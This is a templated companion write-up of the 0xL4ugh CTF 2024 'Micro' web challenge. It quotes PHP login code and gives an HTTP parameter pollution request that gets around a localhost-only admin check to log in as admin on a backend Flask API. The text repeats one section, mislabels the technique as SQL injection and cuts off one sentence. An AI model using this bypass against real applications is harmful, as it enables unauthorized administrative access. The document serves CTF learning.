# Micro

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DDA02FD61EB9EFD6`
> Repository: siunam321/CTF-Writeups
> Original path: 0xL4ugh-CTF-2024/Web/Micro/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/0xL4ugh-CTF-2024/Web/Micro/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 0 XL 4 Ugh CTF 2024
**Difficulty:** 

## Description

Solved by: @josefk, @.h0ps Contributor: @siunam 116 solves / 50 points Difficulty: Easy Author: abdoghazy Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @josefk, @.h0ps Contributor: @siunam 116 solves / 50 points Difficulty: Easy Author: abdoghazy Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Micro and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

burpsuite, python, file, dig

## Phases

### enumeration: Enumeration

Home page: In here, we can see that the index page is a login page. We can try to enter some dummy credentials in it and see what will happen: Upon submission, if the credential was incorrect, it'll return: Response from Flask app: Invalid credentials. Burp Suite HTTP history: When we clicked the "Login" button, it'll send a POST request to / with parameter username, password, and login-submit. Hmm... There's no much we can do, let's read the source code. In this challenge, we can download a fil

```bash
┌[siunam♥Mercury]-(~/ctf/0xL4ugh-CTF-2024/Web/Micro)-[2024.02.11|15:05:41(HKT)]
└> file Micro_togive.zip
Micro_togive.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/0xL4ugh-CTF-2024/Web/Micro)-[2024.02.11|15:05:43(HKT)]
└> unzip Micro_togive.zip
Archive:  Micro_togive.zip
  inflating: init.db
  inflating: init.sh
   creating: src/
  inflating: src/index.php
  inflating: app.py
  inflating: Dockerfile
```

**Expected:** [...]
if(isset($_POST['login-submit']))
{
    if(!empty($_POST['username'])&&!empty($_POST['password']))
    {
        $username=$_POST['username'];
        $password=<REDACTED_SECRET>'password']);
        if(Check_Admin($username) && $_SERVER['REMOTE_ADDR']!=="127.0.0.1")
        {
            die("Admin Login allowed from localhost only : )");
        }
        else
        {
            send_to_api(file_get_contents("php://input"));
        }   

    }
    else
    {
        echo "alert('Please Fill All Fields')";
    }
}
[...]
...
[...]
function Check_Admin($input)
{
    $input=iconv('UTF-8', 'US-ASCII//TRANSLIT', $input);   // Just to Normalize the string to UTF-8
    if(preg_match("/admin/i",$input))
    {
        return true;
    }
    else
    {
        return false;
    }
}
[...]
...
[...]
function send_to_api($data)
{
    $api_url = 'http://127.0.0.1:5000/login';
    $options = [
        'http' => [
            'method' => 'POST',
            'header' => 'Content-Type: application/x-www-form-urlencoded',
            'content' => $data,
        ],
    ];
    $context = stream_context_create($options);
    $result = file_get_contents($api_url, false, $context);

### exploitation: Exploitation

Armed with above information, we can exploit HPP to be authenticated as user admin in Flask WITHOUT getting passed with the check in PHP! Nice! We successfully authenticated as user admin! Flag: <REDACTED_FLAG>

Documented artifact:
POST / HTTP/1.1
Host: {target_ip}:1338

username=admin&username=foobar&password=<REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `0xL4ugh-CTF-2024/Web/Micro/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/0xL4ugh-CTF-2024/Web/Micro/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
